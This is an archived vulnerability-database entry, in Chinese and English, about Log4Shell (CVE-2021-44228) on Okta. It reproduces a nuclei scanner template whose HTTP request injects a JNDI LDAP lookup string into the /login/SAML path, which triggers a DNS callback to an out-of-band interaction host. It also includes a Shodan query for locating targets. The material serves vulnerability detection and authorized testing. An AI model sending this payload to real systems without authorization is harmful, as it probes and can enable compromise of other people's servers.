---
title: 'okta-log4j-rce: Okta - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: okta
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/okta-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/5dQznZ3C0nlTd1d9pTeIy1LTYAp8VAN1yvmOBYBeWaa5-TQsi0nBY8sC736jcQkVC0bqqOxbf4KQr59KlFEQQkTADiyqgai8kqihxakw5w
references:
- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-44228/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/okta-log4j-rce.yaml
- https://sec.okta.com/articles/2021/12/log4shell
- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-45105/
- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-45046/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/okta-log4j-rce.yaml
---

# okta-log4j-rce: Okta - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5dQznZ3C0nlTd1d9pTeIy1LTYAp8VAN1yvmOBYBeWaa5-TQsi0nBY8sC736jcQkVC0bqqOxbf4KQr59KlFEQQkTADiyqgai8kqihxakw5w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：okta
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Okta is susceptible to Log4j JNDI remote code execution. Okta provides cloud software that helps companies manage and secure user authentication into applications, and for developers to build identity controls into applications, website web services and devices.

## PoC

```yaml
id: okta-log4j-rce

info:
  name: Okta - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Okta is susceptible to Log4j JNDI remote code execution. Okta provides cloud software that helps companies manage and secure user authentication into applications, and for developers to build identity controls into applications, website web services and devices.
  reference:
    - https://sec.okta.com/articles/2021/12/log4shell
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
  metadata:
    max-request: 1
    shodan-query: title:"Okta"
  tags: cve,cve2021,rce,jndi,log4j,okta,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        GET /login/SAML?=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}} HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4a0a0047304502201c69c54d424751d30001057592d716bec1b10052fc5a7a95265fa7013c87987e022100a43dff5f62a26bc675978978fd58082f55c6bd890cedf7767d8c14dcdd692a12:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_okta-log4j-rce-okta-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_okta-log4j-rce-okta-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-44228/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/okta-log4j-rce.yaml
- https://sec.okta.com/articles/2021/12/log4shell
- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-45105/
- https://trust.okta.com/security-advisories/okta-radius-server-agent-cve-2021-45046/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/okta-log4j-rce.yaml
